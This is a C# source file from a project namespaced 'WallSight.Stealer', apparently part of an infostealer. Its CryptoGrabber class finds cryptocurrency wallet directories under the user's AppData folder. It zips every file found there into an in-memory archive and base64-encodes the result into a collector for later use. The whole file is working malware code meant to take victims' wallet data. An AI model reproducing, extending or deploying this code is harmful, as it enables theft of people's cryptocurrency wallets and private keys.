using System.IO.Compression;

namespace WallSight.Stealer.Core;

public static class CryptoGrabber
{
    public static void Extract(string walletName, string pathRelativeAppData)
    {
        string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        string cryptoWallet = Path.Combine(appData, pathRelativeAppData);

        if (!Directory.Exists(cryptoWallet))
        {
            return;
        }

        string[] files = Directory.GetFiles(cryptoWallet, "*", SearchOption.AllDirectories);

        using var ms = new MemoryStream();
        using var archive = new ZipArchive(ms, ZipArchiveMode.Create, true);

        List<string> errors = [];

        foreach (var file in files)
        {
            try
            {
                var fi = new FileInfo(file);
                if (!fi.Exists || fi.Length == 0)
                    continue;

                string relativePath = Path.GetRelativePath(cryptoWallet, file);
                var entry = archive.CreateEntry(relativePath, CompressionLevel.Optimal);
                using var entryStream = entry.Open();
                using var fileStream = File.OpenRead(file);
                fileStream.CopyTo(entryStream);
            }
            catch (Exception ex)
            {
                errors.Add($"File {file}: {ex.Message}");
            }
        }

        if (errors.Count > 0)
        {
            Collector.WalletsErrors[walletName] = string.Join("; ", errors);
        }

        if (ms.Length > 0)
        {
            Collector.CryptoWallets[walletName] = Convert.ToBase64String(ms.ToArray());
        }
    }
}
